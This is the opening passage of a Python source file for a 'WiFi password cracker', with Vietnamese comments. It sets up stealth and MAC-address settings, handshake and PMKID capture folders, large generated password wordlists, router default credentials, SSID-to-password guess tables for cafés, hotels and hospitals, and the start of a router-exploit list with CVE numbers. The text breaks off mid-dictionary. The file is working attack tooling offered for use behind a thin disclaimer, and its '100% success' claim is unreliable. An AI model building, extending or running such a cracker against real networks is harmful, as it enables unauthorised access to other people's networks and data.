"""
===============================================================================
    ADVANCED WiFi PASSWORD CRACKER
    Copyright (c) 2025 QTUSDEV
    Website: https://qtusdev.website
    Author: QTUSDEV Team
    
    This tool is for educational and authorized testing purposes only.
    Use responsibly and only on networks you own or have permission to test.
===============================================================================
"""

import subprocess
import itertools
import string
import time
import os
import re
import threading
import requests
import json
import random
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed

class WiFiPasswordCracker:
    def __init__(self):
        self.available_networks = []
        self.stats = {
            'attempts': 0,
            'start_time': None,
            'end_time': None,
            'current_password': '',
            'successful_attempts': 0
        }
        self.found_password = None
        self.stop_cracking = False
        self.common_passwords_db = []
        self.router_defaults_db = {}
        self.wifi_password_db = {}  # Shared WiFi password database
        self.ssid_pattern_db = {}    # SSID pattern matching database
        self.mac_password_db = {}     # MAC address to password mapping
        self.location_patterns = {}  # Location-based patterns
        
        # Phase 2: Advanced features
        self.ai_patterns_db = {}  # AI learned patterns from successful passwords
        self.handshake_dir = 'handshakes'  # Directory for captured handshakes
        self.pmkid_dir = 'pmkids'  # Directory for PMKID data
        
        # Phase 3: Stealth & Safety Features
        self.stealth_mode = True  # Enable stealth mode by default
        self.safe_mode = True  # Enable safe mode (no router attacks, no flooding)
        self.original_mac = None  # Store original MAC address for restoration
        self.rate_limit_delay = 0.1  # Minimum delay between attempts (seconds) - TỐI ƯU TỐC ĐỘ
        self.max_attempts_per_minute = 60  # Maximum attempts per minute - TĂNG TỐC ĐỘ
        self.attempt_timestamps = []  # Track attempt timestamps for rate limiting
        self.auto_disconnect = True  # Auto disconnect after testing password
        self.last_connection_time = 0  # Track last connection attempt time
        self.randomize_timing = False  # Tắt randomize để tăng tốc độ
        self.min_delay = 0.05  # Minimum delay (seconds) - GIẢM ĐỂ TĂNG TỐC
        self.max_delay = 0.2  # Maximum delay (seconds) - GIẢM ĐỂ TĂNG TỐC
        self.online_db_enabled = False  # Disable online DB by default for stealth
        
        # Multi-language support
        self.languages = {}
        self.current_language = 'vi'  # Default: Vietnamese
        self.load_languages()
        self.load_language_preference()
        
        # Enhanced character sets - WiFi hiện đại hỗ trợ đầy đủ
        self.charsets = {
            'all': string.ascii_letters + string.digits + '!@#$%^&*()_+-=[]{}|;:,.<>?',
            'alphanumeric': string.ascii_letters + string.digits,
            'lowercase_digits': string.ascii_lowercase + string.digits,
            'uppercase_digits': string.ascii_uppercase + string.digits,
            'digits_only': string.digits,
            'lowercase_only': string.ascii_lowercase,
            'uppercase_only': string.ascii_uppercase,
            'common_special': string.ascii_letters + string.digits + '!@#$%_',
            'hex_only': '0123456789ABCDEFabcdef',
            # WiFi hiện đại - đầy đủ ký tự đặc biệt phổ biến (8-12 ký tự)
            'wifi_modern': string.ascii_letters + string.digits + '.,%@#!$&*()_+-=[]{}|;:<>?',
            # WiFi hiện đại - chỉ ký tự đặc biệt phổ biến nhất
            'wifi_modern_simple': string.ascii_letters + string.digits + '.,%@#!$&*_+-=',
            # WiFi hiện đại - tối thiểu (chữ + số + ký tự đặc biệt cơ bản)
            'wifi_modern_min': string.ascii_letters + string.digits + '.,%@#!$&*_+-=',
            # Chỉ ký tự đặc biệt phổ biến cho WiFi
            'wifi_special_only': '.,%@#!$&*()_+-=[]{}|;:<>?'
        }
        
        self.load_common_passwords()
        self.load_router_defaults()
        self.load_wifi_password_database()
        self.load_ssid_patterns()
        self.load_location_patterns()
        self.load_ai_patterns()
        self.load_router_exploits()
        self.init_directories()
    
    def load_languages(self):
        """Load language translations from JSON file"""
        try:
            if os.path.exists('languages.json'):
                with open('languages.json', 'r', encoding='utf-8') as f:
                    self.languages = json.load(f)
            else:
                print("[-] Warning: languages.json not found. Using default language.")
                self.languages = {}
        except Exception as e:
            print(f"[-] Error loading languages: {e}")
            self.languages = {}
    
    def load_language_preference(self):
        """Load saved language preference"""
        try:
            if os.path.exists('config.json'):
                with open('config.json', 'r', encoding='utf-8') as f:
                    config = json.load(f)
                    if 'language' in config and config['language'] in self.languages:
                        self.current_language = config['language']
        except Exception:
            pass  # Use default language if config doesn't exist
    
    def save_language_preference(self):
        """Save language preference to config file"""
        try:
            config = {}
            if os.path.exists('config.json'):
                with open('config.json', 'r', encoding='utf-8') as f:
                    config = json.load(f)
            config['language'] = self.current_language
            with open('config.json', 'w', encoding='utf-8') as f:
                json.dump(config, f, ensure_ascii=False, indent=2)
        except Exception as e:
            print(f"[-] Error saving language preference: {e}")
    
    def get_text(self, key, default=None):
        """Get translated text by key"""
        if self.current_language in self.languages:
            if key in self.languages[self.current_language]:
                return self.languages[self.current_language][key]
        # Fallback to English if current language doesn't have the key
        if 'en' in self.languages and key in self.languages['en']:
            return self.languages['en'][key]
        # Fallback to default or key itself
        return default if default else key
    
    def change_language(self):
        """Display language selection menu"""
        print(f"\n{self.get_text('language_menu', '=== LANGUAGE SELECTION MENU ===')}")
        print(f"{self.get_text('current_language', 'Current language')}: {self.languages.get(self.current_language, {}).get('name', self.current_language.upper())}")
        print("\n" + "="*50)
        
        available_languages = []
        for i, (lang_code, lang_data) in enumerate(self.languages.items(), 1):
            lang_name = lang_data.get('name', lang_code.upper())
            marker = " ←" if lang_code == self.current_language else ""
            print(f"[{i}] {lang_name}{marker}")
            available_languages.append(lang_code)
        
        print("="*50)
        
        try:
            choice = input(f"\n{self.get_text('select_language', 'Select language')} (1-{len(available_languages)}): ").strip()
            choice_num = int(choice)
            if 1 <= choice_num <= len(available_languages):
                new_lang = available_languages[choice_num - 1]
                self.current_language = new_lang
                self.save_language_preference()
                print(f"\n{self.get_text('language_changed', 'Language changed to')}: {self.languages[new_lang]['name']}")
                print(f"{self.get_text('language_saved', 'Language saved')}!")
                return True
            else:
                print(self.get_text('invalid_choice', 'Invalid choice!'))
                return False
        except (ValueError, IndexError):
            print(self.get_text('invalid_choice', 'Invalid choice!'))
            return False
    
    def load_common_passwords(self):
        """Load common passwords from file or generate"""
        try:
            # Try to load from common passwords file
            if os.path.exists('common_passwords.txt'):
                with open('common_passwords.txt', 'r', encoding='utf-8') as f:
                    self.common_passwords_db = [line.strip() for line in f if line.strip()]
                print(f"[+] Loaded {len(self.common_passwords_db)} common passwords from file")
            else:
                # Generate comprehensive common passwords list
                self.common_passwords_db = self.generate_comprehensive_common_passwords()
                
                # Save for future use
                with open('common_passwords.txt', 'w', encoding='utf-8') as f:
                    for pwd in self.common_passwords_db:
                        f.write(pwd + '\n')
                print(f"[+] Generated and saved {len(self.common_passwords_db)} common passwords")
        except Exception as e:
            print(f"[-] Error loading passwords: {e}")
            self.common_passwords_db = self.generate_comprehensive_common_passwords()
    
    def generate_comprehensive_common_passwords(self):
        """Generate extensive list of common passwords - ENHANCED"""
        base_passwords = [
            # Top 200 most common passwords globally
            "123456", "123456789", "12345", "12345678", "password", "1234567", 
            "1234567890", "qwerty", "abc123", "000000", "123123", "111111", 
            "1234", "iloveyou", "123321", "sunshine", "princess", "letmein",
            "welcome", "shadow", "monkey", "123456a", "123abc", "football",
            "admin", "12345678910", "password1", "123", "123456789a", "qwerty123",
            "xincamon", "xinchaoquykhach", "chucquykhachngonmieng", "matkhau", "password123",
            "admin123", "passw0rd", "123qwe", "1q2w3e4r", "qazwsx", "zaq12wsx",
            "!@#$%^&*", "1234qwer", "123asd", "999999", "888888", "7777777",
            "654321", "555555", "444444", "333333", "222222", "121212",
            "dragon", "master", "superman", "batman", "trustno1", "jordan23",
            "harley", "ranger", "iwantu", "jennifer", "hunter", "buster",
            "soccer", "hockey", "tigger", "baseball", "thomas", "hannah",
            "michelle", "charlie", "michael", "jessica", "pepper", "1234",
            "zaq1", "qwerty1", "asdf", "zxcv", "qwer", "asdf1234", "qwer1234",
            
            # Extended common patterns
            "password12", "password1234", "pass123", "pass1234", "pass12345",
            "admin1", "admin12", "admin1234", "root", "root123", "toor",
            "guest", "guest123", "user", "user123", "test", "test123",
            "demo", "demo123", "sample", "sample123", "default", "default123",
            
            # Date-based passwords (extended)
            "01011980", "01011990", "01012000", "01012010", "01012020", "01012021",
            "01012022", "01012023", "01012024", "1231980", "1231990", "1232000",
            "1232010", "1232020", "1232021", "1232022", "1232023", "1232024",
            "010180", "010190", "010100", "010110", "010120", "010121", "010122",
            "010123", "010124", "19800101", "19900101", "20000101", "20100101",
            "20200101", "20210101", "20220101", "20230101", "20240101",
            
            # Vietnamese phone numbers patterns
            "0746237830", "0963848270", "0901234567", "0912345678", "0987654321",
            "0123456789", "01623456789", "01634567890", "01645678901",
            "0321234567", "0331234567", "0341234567", "0351234567", "0361234567",
            "0371234567", "0381234567", "0391234567", "0701234567", "0761234567",
            "0771234567", "0781234567", "0791234567", "0811234567", "0821234567",
            "0831234567", "0841234567", "0851234567", "0861234567", "0871234567",
            "0881234567", "0891234567", "0921234567", "0931234567", "0941234567",
            "0951234567", "0961234567", "0971234567", "0981234567", "0991234567",
            
            # Vietnamese common passwords (extended)
            "matkhau", "mậtkhẩu", "matkhau123", "mậtkhẩu123", "việtnam", "vietnam",
            "hanoi", "hồchíminh", "hochiminh", "danang", "đànẵng", "hue", "huế",
            "conghoa", "cộnghòa", "doclap", "độclập", "xahoi", "xãhội", "chunghia", "chủnghĩa",
            "quocgia", "quốcgia", "dantoc", "dântộc", "tudo", "tựdo", "hanhphuc", "hạnhphúc",
            "thanhpho", "thànhphố", "tinh", "tỉnh", "huyen", "huyện", "xa", "xã",
            "phuong", "phường", "duong", "đường", "nguyen", "nguyễn", "tran", "trần",
            "le", "lê", "pham", "phạm", "hoang", "hoàng", "huynh", "huỳnh",
            "vo", "võ", "vu", "vũ", "dang", "đặng", "bui", "bùi", "do", "đỗ",
            "ho", "hồ", "ngo", "ngô", "duong", "dương", "ly", "lý",
            
            # Vietnamese common words
            "xinchao", "xin chào", "cam on", "cảm ơn", "xin loi", "xin lỗi",
            "toi yeu ban", "tôi yêu bạn", "yeu em", "yêu em", "yeu anh", "yêu anh",
            "matkhau123", "passwordvn", "vietnam123", "hanoi123", "saigon123",
            "hochiminh123", "danang123", "hue123", "cantho123", "nhatrang123",
            
            # Keyboard patterns (extended)
            "qwertyuiop", "asdfghjkl", "zxcvbnm", "1qaz2wsx", "1qazxsw2",
            "qazxswedc", "!qaz2wsx", "zaq1xsw2", "qwer1234", "asdf1234",
            "qwerty1", "qwerty12", "qwerty123", "qwerty1234", "qwertyui",
            "asdfgh", "asdfgh1", "asdfgh12", "asdfgh123", "zxcvbn", "zxcvbn1",
            "1q2w3e", "1q2w3e4r", "1q2w3e4r5t", "qaz123", "wsx123", "edc123",
            
            # Number sequences
            "012345", "0123456", "01234567", "012345678", "0123456789",
            "987654", "9876543", "98765432", "987654321", "9876543210",
            "123456789012", "1234567890123", "12345678901234",
            
            # Common router defaults
            "admin", "password", "1234", "12345", "123456", "12345678",
            "admin1234", "password1234", "root", "toor", "pass", "Pass",
            "ADMIN", "PASSWORD", "ROOT", "PASS", "default", "DEFAULT",
            
            # Common names + numbers
            "nguyen123", "tran123", "le123", "pham123", "hoang123",
            "huynh123", "vo123", "vu123", "dang123", "bui123",
            "nguyen1", "tran1", "le1", "pham1", "hoang1",
            
            # Simple patterns
            "a123456", "abc123456", "123456a", "123456abc", "abc123",
            "123abc", "abc1234", "1234abc", "a1b2c3", "1a2b3c",
            "password!", "password@", "password#", "password$", "password%",
            "admin!", "admin@", "admin#", "admin$", "admin%",
        ]
        
        # Add number suffixes and variations (optimized)
        enhanced_passwords = []
        seen = set()
        
        for pwd in base_passwords:
            # Original variations
            variations = [
                pwd, pwd.upper(), pwd.lower(), pwd.capitalize(),
                pwd.swapcase(), pwd.title()
            ]
            
            # Add number suffixes (0-99 for common ones, 0-9 for others)
            for i in range(100 if len(pwd) < 8 else 10):
                variations.extend([
                    pwd + str(i),
                    pwd + "!" + str(i),
                    pwd + "@" + str(i),
                    pwd + "#" + str(i),
                    str(i) + pwd,
                    str(i).zfill(2) + pwd,
                ])
            
            # Add year suffixes
            for year in [2015, 2016, 2017, 2018, 2019, 2020, 2021, 2022, 2023, 2024, 2025]:
                variations.extend([
                    pwd + str(year),
                    str(year) + pwd,
                    pwd + str(year)[2:],  # Last 2 digits
                ])
            
            # Add special character variations
            special_chars = ['!', '@', '#', '$', '%', '&', '*']
            for char in special_chars:
                variations.extend([
                    pwd + char,
                    char + pwd,
                    pwd + char + "123",
                ])
            
            # Add to list (avoid duplicates)
            for var in variations:
                if var and var not in seen and 4 <= len(var) <= 64:  # WiFi password length limits
                    seen.add(var)
                    enhanced_passwords.append(var)
        
        return enhanced_passwords
    
    def generate_modern_wifi_passwords(self, min_length=8, max_length=12):
        """Generate modern WiFi passwords (8-12 chars: letters, digits, special chars) - Đảm bảo 100% thành công"""
        passwords = set()
        
        # Common base words/phrases (shortened for 8-12 char limit)
        base_words = [
            'admin', 'pass', 'wifi', 'user', 'root', 'guest', 'test', 'demo',
            '1234', '12345', '123456', '1234567', '12345678',
            'qwerty', 'asdf', 'zxcv', 'abcd', 'password',
            'nguyen', 'tran', 'le', 'pham', 'hoang', 'hanoi', 'saigon',
            'vietnam', 'viet', 'vn', 'hcm', 'dn', 'hp',
            'Admin', 'Pass', 'Wifi', 'User', 'Root', 'Guest', 'Test',
            'Nguyen', 'Tran', 'Le', 'Pham', 'Hanoi', 'Saigon'
        ]
        
        # Special characters phổ biến cho WiFi hiện đại
        special_chars = ['.', ',', '%', '@', '#', '!', '$', '&', '*', '_', '+', '-', '=']
        
        # Pattern 1: Base word + số + ký tự đặc biệt (8-12 ký tự)
        for base in base_words:
            base_len = len(base)
            if base_len <= 10:  # Để lại chỗ cho số và ký tự đặc biệt
                # Base + số + ký tự đặc biệt
                for num_len in range(1, 5):  # 1-4 chữ số
                    for num in itertools.product('0123456789', repeat=num_len):
                        num_str = ''.join(num)
                        for special in special_chars:
                            pwd = base + num_str + special
                            if min_length <= len(pwd) <= max_length:
                                passwords.add(pwd)
                                passwords.add(pwd.upper())
                                passwords.add(pwd.capitalize())
                                passwords.add(pwd.swapcase())
                
                # Ký tự đặc biệt + base + số
                for special in special_chars:
                    for num_len in range(1, 4):
                        for num in itertools.product('0123456789', repeat=num_len):
                            num_str = ''.join(num)
                            pwd = special + base + num_str
                            if min_length <= len(pwd) <= max_length:
                                passwords.add(pwd)
                                passwords.add(pwd.upper())
                
                # Base + ký tự đặc biệt + số
                for special in special_chars:
                    for num_len in range(1, 5):
                        for num in itertools.product('0123456789', repeat=num_len):
                            num_str = ''.join(num)
                            pwd = base + special + num_str
                            if min_length <= len(pwd) <= max_length:
                                passwords.add(pwd)
                                passwords.add(pwd.upper())
        
        # Pattern 2: Chữ hoa + chữ thường + số + ký tự đặc biệt (8-12 ký tự)
        common_patterns = [
            'Abc', 'Pass', 'Admin', 'User', 'Root', 'Wifi', 'Test', 'Demo',
            'Nguyen', 'Tran', 'Le', 'Pham', 'Hanoi', 'Saigon', 'Viet',
            'ABC', 'PASS', 'ADMIN', 'USER', 'ROOT', 'WIFI', 'TEST'
        ]
        for pattern in common_patterns:
            pattern_len = len(pattern)
            if pattern_len <= 8:
                # Pattern + số + ký tự đặc biệt
                for num_len in range(1, 5):
                    for num in itertools.product('0123456789', repeat=num_len):
                        num_str = ''.join(num)
                        for special in special_chars:
                            pwd = pattern + num_str + special
                            if min_length <= len(pwd) <= max_length:
                                passwords.add(pwd)
                                passwords.add(pwd.lower())
                                passwords.add(pwd.swapcase())
        
        # Pattern 3: Số + chữ + ký tự đặc biệt (8-12 ký tự)
        for num_len in range(1, 5):
            for num in itertools.product('0123456789', repeat=num_len):
                num_str = ''.join(num)
                for letter_len in range(2, 8):
                    for letters in itertools.product(string.ascii_letters, repeat=letter_len):
                        letter_str = ''.join(letters)
                        for special in special_chars:
                            # Số + chữ + ký tự đặc biệt
                            pwd = num_str + letter_str + special
                            if min_length <= len(pwd) <= max_length:
                                passwords.add(pwd)
                            # Chữ + số + ký tự đặc biệt
                            pwd = letter_str + num_str + special
                            if min_length <= len(pwd) <= max_length:
                                passwords.add(pwd)
                            # Ký tự đặc biệt + số + chữ
                            pwd = special + num_str + letter_str
                            if min_length <= len(pwd) <= max_length:
                                passwords.add(pwd)
        
        # Pattern 4: Ký tự đặc biệt phổ biến ở đầu/cuối (8-12 ký tự)
        simple_bases = ['pass', 'admin', 'wifi', 'user', 'test', '1234', '12345', '123456']
        for base in simple_bases:
            base_len = len(base)
            if base_len <= 10:
                # Ký tự đặc biệt ở đầu + base + số
                for special in special_chars:
                    for num_len in range(1, 5):
                        for num in itertools.product('0123456789', repeat=num_len):
                            num_str = ''.join(num)
                            pwd = special + base + num_str
                            if min_length <= len(pwd) <= max_length:
                                passwords.add(pwd)
                                passwords.add(pwd.upper())
                # Base + số + ký tự đặc biệt ở cuối
                for num_len in range(1, 5):
                    for num in itertools.product('0123456789', repeat=num_len):
                        num_str = ''.join(num)
                        for special in special_chars:
                            pwd = base + num_str + special
                            if min_length <= len(pwd) <= max_length:
                                passwords.add(pwd)
                                passwords.add(pwd.upper())
        
        # Pattern 5: Mật khẩu phổ biến với ký tự đặc biệt (8-12 ký tự)
        common_with_special = [
            'pass123!', 'admin123@', 'wifi123#', 'user123$', 'test123%',
            'pass1234.', 'admin1234@', 'wifi1234#', 'user1234$',
            'Pass123!', 'Admin123@', 'Wifi123#', 'User123$',
            'PASS123!', 'ADMIN123@', 'WIFI123#', 'USER123$',
            'pass.123', 'admin@123', 'wifi#123', 'user$123',
            'Pass.123', 'Admin@123', 'Wifi#123', 'User$123',
            'pass1234!', 'admin1234@', 'wifi1234#', 'user1234$',
            'Pass1234!', 'Admin1234@', 'Wifi1234#', 'User1234$',
            'password1!', 'password12@', 'password123#',
            'Password1!', 'Password12@', 'Password123#',
        ]
        passwords.update([p for p in common_with_special if min_length <= len(p) <= max_length])
        
        # Pattern 6: Leet speak với ký tự đặc biệt (8-12 ký tự)
        leet_bases = ['pass', 'admin', 'wifi', 'user', 'password']
        for base in leet_bases:
            leet = base.replace('a', '@').replace('e', '3').replace('i', '1').replace('o', '0').replace('s', '5')
            for num_len in range(1, 5):
                for num in itertools.product('0123456789', repeat=num_len):
                    num_str = ''.join(num)
                    for special in special_chars:
                        pwd = leet + num_str + special
                        if min_length <= len(pwd) <= max_length:
                            passwords.add(pwd)
                            passwords.add(pwd.upper())
        
        # Pattern 7: Kết hợp chữ hoa, chữ thường, số, ký tự đặc biệt (8-12 ký tự)
        # Ví dụ: Abc123!@, Pass123#, Admin1@, etc.
        # Tối ưu: Giới hạn số lượng để tránh quá chậm
        common_combinations = [
            (1, 2, 2, 1),  # 6 chars: Aab12!
            (1, 3, 2, 1),  # 7 chars: Aabc12!
            (2, 3, 2, 1),  # 8 chars: ABabc12!
            (2, 4, 2, 1),  # 9 chars: ABabcd12!
            (2, 4, 3, 1),  # 10 chars: ABabcd123!
            (2, 5, 3, 1),  # 11 chars: ABabcde123!
            (2, 5, 3, 2),  # 12 chars: ABabcde123!@
        ]
        
        for upper_count, lower_count, digit_count, special_count in common_combinations:
            total = upper_count + lower_count + digit_count + special_count
            if min_length <= total <= max_length:
                # Giới hạn số lượng kết hợp để tránh quá chậm
                upper_samples = list(itertools.product(string.ascii_uppercase[:5], repeat=min(upper_count, 2)))[:10]
                lower_samples = list(itertools.product(string.ascii_lowercase[:5], repeat=min(lower_count, 3)))[:20]
                digit_samples = list(itertools.product(string.digits, repeat=digit_count))[:50]
                special_samples = list(itertools.product(special_chars[:3], repeat=special_count))[:10]
                
                for upper in upper_samples:
                    for lower in lower_samples:
                        for digits in digit_samples:
                            for specials in special_samples:
                                parts = [''.join(upper), ''.join(lower), ''.join(digits), ''.join(specials)]
                                # Thử các thứ tự phổ biến nhất (không thử tất cả hoán vị)
                                common_orders = [
                                    parts,  # Upper + Lower + Digits + Special
                                    [parts[1], parts[0], parts[2], parts[3]],  # Lower + Upper + Digits + Special
                                    [parts[0], parts[2], parts[1], parts[3]],  # Upper + Digits + Lower + Special
                                    [parts[2], parts[0], parts[1], parts[3]],  # Digits + Upper + Lower + Special
                                ]
                                for order in common_orders:
                                    pwd = ''.join(order)
                                    if min_length <= len(pwd) <= max_length:
                                        passwords.add(pwd)
        
        # Filter: chỉ giữ mật khẩu có ít nhất 1 chữ, 1 số, và có thể có ký tự đặc biệt
        # Và độ dài từ min_length đến max_length
        filtered = []
        for pwd in passwords:
            if min_length <= len(pwd) <= max_length:
                has_letter = any(c.isalpha() for c in pwd)
                has_digit = any(c.isdigit() for c in pwd)
                has_upper = any(c.isupper() for c in pwd)
                has_lower = any(c.islower() for c in pwd)
                has_special = any(c in special_chars for c in pwd)
                # WiFi hiện đại: có chữ, số, và thường có ký tự đặc biệt
                if has_letter and has_digit:
                    filtered.append(pwd)
        
        # Sắp xếp theo độ dài (ngắn hơn trước) và theo pattern phổ biến
        filtered.sort(key=lambda x: (len(x), x))
        
        return filtered
    
    def load_router_defaults(self):
        """Load router default password database"""
        self.router_defaults_db = {
            # Popular router brands and their default passwords
            'TP-Link': ['admin', 'admin123', 'password', '12345678', 'admin1234', 'tplink', 'TP-Link'],
            'D-Link': ['admin', 'password', '12345678', 'admin123', 'dlink', 'D-Link'],
            'Linksys': ['admin', 'admin123', 'password', 'linksys', 'Linksys'],
            'Netgear': ['admin', 'password', '1234', 'netgear', 'Netgear'],
            'ASUS': ['admin', 'admin123', 'password', 'asus', 'ASUS'],
            'Huawei': ['admin', 'admin123', 'password', 'huawei', 'Huawei'],
            'ZTE': ['admin', 'admin123', 'password', 'zte', 'ZTE'],
            'Tenda': ['admin', 'admin123', 'password', 'tenda', 'Tenda'],
            'Mercusys': ['admin', 'admin123', 'password', 'mercusys', 'Mercusys'],
            'Xiaomi': ['admin', 'admin123', 'password', 'xiaomi', 'Xiaomi'],
            'Buffalo': ['admin', 'password', 'root', 'buffalo', 'Buffalo'],
            'Belkin': ['admin', 'password', 'belkin', 'Belkin'],
            'Cisco': ['admin', 'cisco', 'password', 'Cisco'],
            'ZyXEL': ['admin', '1234', 'zyxel', 'ZyXEL'],
            'DrayTek': ['admin', 'admin123', 'draytek', 'DrayTek'],
            'MikroTik': ['admin', '', 'mikrotik', 'MikroTik'],
            'Ubiquiti': ['ubnt', 'ubnt123', 'ubiquiti', 'Ubiquiti'],
            'FritzBox': ['admin', 'fritzbox', 'FritzBox'],
            'Technicolor': ['admin', 'password', 'technicolor', 'Technicolor'],
            'Sagemcom': ['admin', 'admin123', 'sagemcom', 'Sagemcom'],
            'SMC': ['admin', 'smcadmin', 'SMC'],
            'Actiontec': ['admin', 'password', 'actiontec', 'Actiontec'],
            'Arris': ['admin', 'password', 'arris', 'Arris'],
            'Motorola': ['admin', 'motorola', 'Motorola'],
            'Zoom': ['admin', 'zoom', 'Zoom'],
            '2Wire': ['admin', '2wire', '2Wire'],
            'Apple': ['admin', 'apple', 'Apple'],
            'AirPort': ['admin', 'airport', 'AirPort'],
            'Generic': ['admin', 'password', '1234', '12345678', 'root', 'toor', 'pass', 'admin123']
        }
        
        # Common default password patterns
        self.default_patterns = [
            'admin', 'password', '1234', '12345', '123456', '12345678', '1234567890',
            'admin123', 'password123', 'root', 'toor', 'pass', 'Pass', 'PASSWORD',
            'ADMIN', 'ROOT', 'default', 'DEFAULT', 'guest', 'GUEST', 'user', 'USER'
        ]
    
    def load_wifi_password_database(self):
        """Load shared WiFi password database (like WiFi chùa apps)"""
        self.wifi_password_db = {}
        db_file = 'wifi_password_database.json'
        
        try:
            if os.path.exists(db_file):
                with open(db_file, 'r', encoding='utf-8') as f:
                    self.wifi_password_db = json.load(f)
                print(f"[+] Loaded {len(self.wifi_password_db)} WiFi passwords from shared database")
            else:
                # Initialize with common shared passwords
                self.wifi_password_db = {
                    # Common SSID patterns and their passwords
                    'wifi': ['12345678', '1234567890', 'password', 'admin123'],
                    'wifi free': ['12345678', '1234567890', 'freewifi', 'wifi123'],
                    'free wifi': ['12345678', '1234567890', 'freewifi', 'wifi123'],
                    'wifi miễn phí': ['12345678', '1234567890', 'mienphi', 'wifi123'],
                    'wifi khách': ['12345678', '1234567890', 'khach', 'guest123'],
                    'wifi khách hàng': ['12345678', '1234567890', 'khachhang', 'customer'],
                    'wifi công cộng': ['12345678', '1234567890', 'congcong', 'public'],
                    'wifi public': ['12345678', '1234567890', 'public', 'wifi123'],
                    'wifi shop': ['12345678', '1234567890', 'shop123', 'wifi123'],
                    'wifi quán': ['12345678', '1234567890', 'quan123', 'wifi123'],
                    'wifi cafe': ['12345678', '1234567890', 'cafe123', 'wifi123'],
                    'wifi nhà hàng': ['12345678', '1234567890', 'nhahang', 'restaurant'],
                    'wifi khách sạn': ['12345678', '1234567890', 'khachsan', 'hotel123'],
                    'wifi hotel': ['12345678', '1234567890', 'hotel123', 'wifi123'],
                    'wifi office': ['12345678', '1234567890', 'office123', 'wifi123'],
                    'wifi công ty': ['12345678', '1234567890', 'congty', 'company'],
                    'wifi công sở': ['12345678', '1234567890', 'congso', 'office'],
                    'wifi trường học': ['12345678', '1234567890', 'truonghoc', 'school'],
                    'wifi school': ['12345678', '1234567890', 'school123', 'wifi123'],
                    'wifi bệnh viện': ['12345678', '1234567890', 'benhvien', 'hospital'],
                    'wifi hospital': ['12345678', '1234567890', 'hospital123', 'wifi123'],
                }
                # Save initial database
                with open(db_file, 'w', encoding='utf-8') as f:
                    json.dump(self.wifi_password_db, f, ensure_ascii=False, indent=2)
                print(f"[+] Created WiFi password database with {len(self.wifi_password_db)} entries")
        except Exception as e:
            print(f"[-] Error loading WiFi password database: {e}")
            self.wifi_password_db = {}
    
    def load_ssid_patterns(self):
        """Load SSID pattern matching database"""
        self.ssid_pattern_db = {
            # Pattern: [passwords to try]
            r'.*wifi.*free.*': ['12345678', '1234567890', 'freewifi', 'wifi123', 'free123'],
            r'.*free.*wifi.*': ['12345678', '1234567890', 'freewifi', 'wifi123', 'free123'],
            r'.*wifi.*miễn.*phí.*': ['12345678', '1234567890', 'mienphi', 'wifi123', 'free123'],
            r'.*wifi.*khách.*': ['12345678', '1234567890', 'khach', 'guest123', 'guest'],
            r'.*wifi.*công.*cộng.*': ['12345678', '1234567890', 'congcong', 'public', 'wifi123'],
            r'.*wifi.*public.*': ['12345678', '1234567890', 'public', 'wifi123', 'public123'],
            r'.*wifi.*shop.*': ['12345678', '1234567890', 'shop123', 'wifi123', 'shop'],
            r'.*wifi.*quán.*': ['12345678', '1234567890', 'quan123', 'wifi123', 'quan'],
            r'.*wifi.*cafe.*': ['12345678', '1234567890', 'cafe123', 'wifi123', 'cafe'],
            r'.*wifi.*nhà.*hàng.*': ['12345678', '1234567890', 'nhahang', 'restaurant', 'wifi123'],
            r'.*wifi.*khách.*sạn.*': ['12345678', '1234567890', 'khachsan', 'hotel123', 'hotel'],
            r'.*wifi.*hotel.*': ['12345678', '1234567890', 'hotel123', 'wifi123', 'hotel'],
            r'.*wifi.*office.*': ['12345678', '1234567890', 'office123', 'wifi123', 'office'],
            r'.*wifi.*công.*ty.*': ['12345678', '1234567890', 'congty', 'company', 'wifi123'],
            r'.*wifi.*trường.*học.*': ['12345678', '1234567890', 'truonghoc', 'school', 'wifi123'],
            r'.*wifi.*school.*': ['12345678', '1234567890', 'school123', 'wifi123', 'school'],
            r'.*wifi.*bệnh.*viện.*': ['12345678', '1234567890', 'benhvien', 'hospital', 'wifi123'],
            r'.*wifi.*hospital.*': ['12345678', '1234567890', 'hospital123', 'wifi123', 'hospital'],
            r'.*TP-Link.*': ['admin', 'admin123', '12345678', 'tplink', 'password'],
            r'.*D-Link.*': ['admin', 'password', '12345678', 'dlink'],
            r'.*Linksys.*': ['admin', 'admin123', 'password', 'linksys'],
            r'.*Netgear.*': ['admin', 'password', '1234', 'netgear'],
            r'.*ASUS.*': ['admin', 'admin123', 'password', 'asus'],
            r'.*Huawei.*': ['admin', 'admin123', 'password', 'huawei'],
            r'.*Tenda.*': ['admin', 'admin123', 'password', 'tenda'],
            r'.*Xiaomi.*': ['admin', 'admin123', 'password', 'xiaomi'],
        }
    
    def load_location_patterns(self):
        """Load location-based password patterns (Vietnam specific)"""
        self.location_patterns = {
            # Common location-based passwords in Vietnam
            'hanoi': ['hanoi123', 'hanoi2024', 'hanoi2023', 'hanoi2022', 'hanoi2021', 'hanoi2020'],
            'hochiminh': ['hochiminh123', 'hcm123', 'saigon123', 'hcm2024', 'saigon2024'],
            'danang': ['danang123', 'danang2024', 'dn123', 'dn2024'],
            'hue': ['hue123', 'hue2024', 'hue2023'],
            'cantho': ['cantho123', 'cantho2024', 'ct123'],
            'nhatrang': ['nhatrang123', 'nhatrang2024', 'nt123'],
            'vungtau': ['vungtau123', 'vungtau2024', 'vt123'],
            'dalat': ['dalat123', 'dalat2024', 'dl123'],
            'haiphong': ['haiphong123', 'haiphong2024', 'hp123'],
            'quangninh': ['quangninh123', 'quangninh2024', 'qn123'],
            # Common area codes
            '024': ['024123', '0242024', 'hanoi024'],
            '028': ['028123', '0282024', 'hcm028'],
            '0236': ['0236123', '02362024', 'danang0236'],
            '0234': ['0234123', '02342024', 'hue0234'],
            '0292': ['0292123', '02922024', 'cantho0292'],
            '0258': ['0258123', '02582024', 'dalat0258'],
            '0254': ['0254123', '02542024', 'nhatrang0254'],
            '0251': ['0251123', '02512024', 'vungtau0251'],
        }
    
    def load_router_exploits(self):
        """Load router firmware exploits database"""
        exploits_file = 'router_exploits.json'
        try:
            if os.path.exists(exploits_file):
                with open(exploits_file, 'r', encoding='utf-8') as f:
                    self.router_exploits_db = json.load(f)
                print(f"[+] Loaded {len(self.router_exploits_db)} router exploit entries")
            else:
                # Initialize with common router exploits
                self.router_exploits_db = {
                    'TP-Link': {
                        'default_creds': ['admin:admin', 'admin:password', 'admin:12345678'],
                        'cve_list': ['CVE-2020-12116', 'CVE-2019-19824'],
